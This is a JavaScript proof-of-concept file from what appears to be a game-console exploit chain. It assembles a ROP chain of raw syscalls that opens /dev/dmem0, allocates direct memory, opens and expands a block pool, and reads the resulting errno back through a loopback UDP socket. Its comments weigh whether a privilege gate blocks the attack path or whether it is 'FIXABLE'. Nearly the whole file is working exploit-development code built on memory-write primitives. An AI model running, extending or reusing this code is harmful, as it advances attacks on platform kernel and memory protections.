// Finding 1 re-adjudication — read the TRUE errno of the blockpool expand failure, using the
// console-PROVEN in-ROP UDP errno carrier (NOT the old late poc_main read_memory, which read 0).
//
// Prior console result: full bring-up (dmem0 open OK, DMEM alloc 0xc0288011 OK -> phys, blockpool_open
// OK) but expand 0xc020a801 -> -1, cause only inferred statically (finding1-dmem-path: pool needs a
// GPU-VA container aperture built by Gnm/graphics VA init; container switch gated by priv_check 0x2ad).
// Real errno settles it:
//   EPERM(1)/EACCES(13) -> privilege gate (consistent with container-aperture priv theory) -> blocked
//   ENOMEM(12)          -> container holds no usable DMEM for the pool -> budget problem
//   EINVAL(22)          -> the expand ARG is malformed (wrong GPU-VA window) -> FIXABLE, retune xp
//   EFAULT(14)          -> bad buffer pointer
// errno carrier: socket/bind/sendto/recvfrom self-loopback captures *errno in-ROP right after expand.
// Non-destructive: only grows our own fresh pool (no-op on failure). Lint: ./lint.sh dce_f1errno.js

const SYS_OPEN = 0x5;
const SYS_IOCTL = 0x36;
const SYS_BLOCKPOOL_OPEN = 0x28d;
const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const DMEM_ALLOC_MAIN = 0xc0288011n;
const BP_EXPAND = 0xc020a801n;
// O_RDWR, O_NONBLOCK, AF_INET, SOCK_DGRAM are core.js globals — do not redeclare.
const N = 0x200000n; // 2 MiB
const GPUVA_HI = 0x5000000000n;
const PORT = 0x3039;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const path = malloc(16);
  const nm = '/dev/dmem0';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const ab = malloc(0x28);
  for (let i = 0; i < 0x28; i += 8) write64(ab + i, 0n);
  write64(ab + 0x08, GPUVA_HI);
  write64(ab + 0x10, N);
  write64(ab + 0x18, N);
  write32(ab + 0x20, 0); // WB_ONION

  const xp = malloc(0x20);
  for (let i = 0; i < 0x20; i += 8) write64(xp + i, 0n);
  write64(xp + 0x00, N);
  write64(xp + 0x10, GPUVA_HI);

  // errno carrier buffers
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);
  const scratch = malloc(8);
  write32(scratch, 0x5a5a5a5a);

  const dopen = poc_syscall(SYS_OPEN, [path, O_RDWR | O_NONBLOCK, 0]);
  const alloc = poc_syscall(SYS_IOCTL, [0, DMEM_ALLOC_MAIN, ab]);
  const bopen = poc_syscall(SYS_BLOCKPOOL_OPEN, [0]);
  const expand = poc_syscall(SYS_IOCTL, [0, BP_EXPAND, xp]);
  dopen.forward = [{ to: alloc, arg: 0 }];
  bopen.forward = [{ to: expand, arg: 0 }];

  // in-ROP errno carrier: capture *errno RIGHT AFTER expand, before any clobber
  const errcall = { address: native_context.targets.errno_fn, args: [] };
  const sock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]); sock.socket = true;
  const bind = poc_syscall(SYS_BIND, [0, sa, 16]); bind.fd = true;
  const send = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); send.fd = true;
  const recv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]); recv.fd = true;
  errcall.forward = [{ to: send, arg: 1 }];

  // slots: 0 getpid,1 dopen,2 alloc,3 bopen,4 expand,5 errno_ptr,6 sock,7 bind,8 sendto,9 recvfrom
  st = { dopen: 1, alloc: 2, bopen: 3, expand: 4, errptr: 5, sock: 6, bind: 7, send: 8, recv: 9,
    ab_off: ab - backing, scratch_off: scratch - backing };
  // expand must precede errcall so TLS errno reflects expand; sock/bind must precede send/recv.
  return [dopen, alloc, bopen, expand, errcall, sock, bind, send, recv];
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }
function errname(n) {
  const m = { '0': 'OK', '1': 'EPERM', '12': 'ENOMEM', '13': 'EACCES', '14': 'EFAULT', '22': 'EINVAL', '35': 'EAGAIN' };
  return m['' + n] || `errno=${n}`;
}

function poc_main() {
  if (!st) { beacon('F1E', 'state missing'); flush_beacons(); return; }
  const dfd = res32(st.dopen), ar = res32(st.alloc), bfd = res32(st.bopen), er = res32(st.expand);
  const sock = res32(st.sock), bind = res32(st.bind), send = res32(st.send), recv = res32(st.recv);
  const lo = stage_view.getUint32(st.ab_off, true) >>> 0;
  const hi = stage_view.getUint32(st.ab_off + 4, true) >>> 0;
  const phys = (BigInt(hi) << 32n) | BigInt(lo);
  const errno_val = stage_view.getUint32(st.scratch_off, true) >>> 0;
  const carrier_ok = sock >= 0 && bind === 0 && recv === 4;

  beacon('F1E', `dmem_fd=${dfd} alloc=${ar} phys=0x${phys.toString(16)} bp_fd=${bfd} expand=${er} | carrier[sock=${sock} bind=${bind} send=${send} recv=${recv}] errno=${carrier_ok ? errno_val + '(' + errname(errno_val) + ')' : 'CARRIER-FAIL'}`);
  flush_beacons();

  let verdict;
  if (bfd < 0) verdict = 'blockpool_open failed — unexpected, re-check';
  else if (er === 0) verdict = 'EXPAND OK (ret 0) — pool populated! F1 reachable, re-run bringup to mmap';
  else if (!carrier_ok) verdict = `expand=-1 but errno carrier failed (sock/bind/recv bad) — errno unread; inspect carrier`;
  else if (errno_val === 1 || errno_val === 13) verdict = `expand ${errname(errno_val)} — PRIVILEGE GATE (confirms GPU-VA container-aperture priv theory); F1 blocked`;
  else if (errno_val === 12) verdict = 'expand ENOMEM — container has no usable DMEM for pool; budget problem';
  else if (errno_val === 22) verdict = 'expand EINVAL — expand ARG malformed (GPU-VA window?); FIXABLE — retune xp layout';
  else if (errno_val === 14) verdict = 'expand EFAULT — bad buffer pointer; fix xp';
  else verdict = `expand errno=${errno_val}(${errname(errno_val)}) — inspect`;
  beacon('F1E', `VERDICT ${verdict}`);
  flush_beacons();
}
